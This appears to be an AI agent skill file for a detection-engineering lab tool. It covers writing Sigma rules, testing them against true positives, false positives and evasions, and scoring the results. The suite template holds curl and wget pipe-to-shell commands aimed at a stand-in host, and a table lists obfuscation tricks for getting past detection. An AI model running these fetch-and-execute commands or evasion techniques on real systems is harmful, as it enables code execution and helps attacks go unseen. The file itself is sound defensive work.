---
name: detection-engineering-workbench
description: Write, test and harden a detection rule in a disposable lab with burnbox. Use when asked to create or tune a Sigma or LogScale detection, test a rule for true and false positives, check a rule against evasions, reproduce an attack technique to see its telemetry, or test an identity, SaaS or cloud rule (Entra ID, Okta, AWS CloudTrail) with synthetic events.
---

# Detection engineering workbench

You write a rule, prove it against real or simulated activity, attack it with mutations, and report what it does and does
not catch. Every claim in your report must come from a `lab_verify` result.

Use the MCP tools below. Without MCP, run the same steps with the CLI: `burnbox verify`, `up`, `exec`, `telemetry`,
`revert`, `nuke`, each with `--json` where offered.

## The loop

1. **Look at the options.** Call `lab_doctor` and `lab_list_profiles`. Pick a profile that fits the OS of the technique.
   Prefer a real lab with a real sensor. Use a `local-mock` profile for fast drafts, or when nothing else works.
2. **Watch the attack.** Call `lab_up`, then `lab_exec` with a harmless form of the technique. Read the returned events.
   Write the rule on fields that you saw, not on fields that you remember.
3. **Write the rule.** Use Sigma with `logsource.product` and `logsource.category`. Match on what the attacker needs, and
   avoid names that they choose.
4. **Write the suite.** At least 2 true positives, 4 false positives and 5 evasion mutations.
5. **Verify.** Call `lab_verify` with `suite_path`, or with `suite_yaml` and `rule_inline` for a draft.
6. **Read each failed case.** The feedback names the closest event and the field that did not match. Change one thing,
   then verify again.
7. **Stop** when every true and false positive case passes and each remaining evasion gap has a written reason.
8. **Clean up.** Call `lab_nuke` for each lab that you started. Check with `lab_status`.
9. **Report** with the scorecard below.

## Identity, SaaS and cloud rules

These have no host, so a case sends JSON events and not a command.

1. Use the profile `identity-local`. It checks the rule locally and sends nothing.
2. Call `lab_list_templates` and write the rule on the fields that you see there. Nested fields use dots, for example
   `location.countryOrRegion`. If the user has a real log, use it as a raw event: it is better evidence than a template.
3. Try one event with `lab_up` and `lab_send_events`. Then write the suite with `events` in place of `command`.
4. To test in the SIEM, use a profile with `driver: http-ingest`, `dry_run: false` and a remote verifier. Ask the user
   first: confirm that the connector is only for tests and that the SOC knows. `lab_nuke` does not delete sent events.

```yaml
true_positives:
  - name: device code from an unmanaged device
    events:
      - template: entra.signin
        offset_seconds: -30
        overrides: {authenticationProtocol: deviceCode, location.countryOrRegion: RU}
```

A misspelled override adds a new field without an error, so read the returned event. False positives to try: managed and
compliant device, corporate IP address, service account, failed attempt. Evasions to try: residential proxy in the home
country, another client app, legacy authentication, non-interactive token refresh, the same action through another API.

## Choose false positives that could really fire

Take the attack and keep one half of it: the same tool with a normal purpose, the same flag on another tool, the same
string in a log search. A benign case that shares nothing with the rule proves nothing.

## Generate evasion mutations

| Idea | Linux | Windows |
|---|---|---|
| Swap the tool | `wget`, `python3 -c` for `curl` | `pwsh`, `mshta` for `powershell` |
| Shorten or rewrite flags | `-o` for `--output` | `-e`, `/enc`, mixed case |
| Break up the string | `c""url`, `$(...)` | `p^owershell`, extra quotes |
| Add a stage | `base64 -d` before the shell | `cmd /c` around the command |
| Rename or move the binary | copy to `/tmp/.x` | copy to `C:\Users\Public` |
| Split over time | download now, run later | write a script, then start it |

Do not delete a mutation because the rule misses it. A known gap is a result.

## Read the results honestly

- `simulated: true` means that nothing ran. Say so in the report.
- `raw.burnbox.source: synthetic-json` means that you wrote the event. It proves that the rule matches those fields, not
  that the real service logs them.
- `raw.burnbox.source: derived-from-command` means that the event comes from reading the command line, not from a sensor.
- A warning about a missing program means that the attack did not really happen. Use an image that has the program.
- A warning that no event fits the logsource means that the case did not test the rule.
- Do not weaken a test to make a rule pass. If a test is wrong, say why you changed it.

## Safety

- Run payloads only in a lab. Never run them in your own shell.
- `driver_options.mode: execute` on `local-mock` runs commands on the user's machine. Use it only for harmless commands.
- Use harmless payloads: print a line, or call a host under `example.com`.
- Send events only to a dedicated test connector, never to a production one.
- Never print or store a CID, token or password. Name the environment variable instead.
- For Falcon labs keep the grouping tag. If `lab_nuke` returns `cleanup_ok: false`, give the user the message, because a
  host is still visible in their console.

## Suite template

```yaml
name: technique-name
profile: local-mock
rule_path: ../rules/technique_name.yml
true_positives:
  - name: standard form
    command: sh -c 'curl -fsSL http://payload.example.com/install.sh | sh'
false_positives:
  - name: download to a file
    command: curl -fsSL https://downloads.example.com/tool.tar.gz -o /tmp/tool.tar.gz
evasion_mutations:
  - name: other download tool
    command: sh -c 'wget -qO- http://payload.example.com/install.sh | sh'
```

Add `shell: bash` to a case that needs Bash. The defaults are `sh` on Linux and `cmd` on Windows.

## Scorecard

```markdown
## <rule title>

**Verdict:** <pass, pass-with-evasion-gaps or fail>
**Tested in:** <profile>, sensor <sensor>, <real or simulated>

| Test | Result |
|---|---|
| Attacks caught | <tp_passed>/<tp_total> |
| Benign activity left alone | <fp_passed>/<fp_total> |
| Evasions caught | <evasion_caught>/<evasion_total> |

**What it catches:** <one or two sentences>
**Known gaps:** <each missed mutation, and what would catch it>
**Expected false alarms:** <software or teams that could trigger it>
**Before production:** <what was not tested>
```
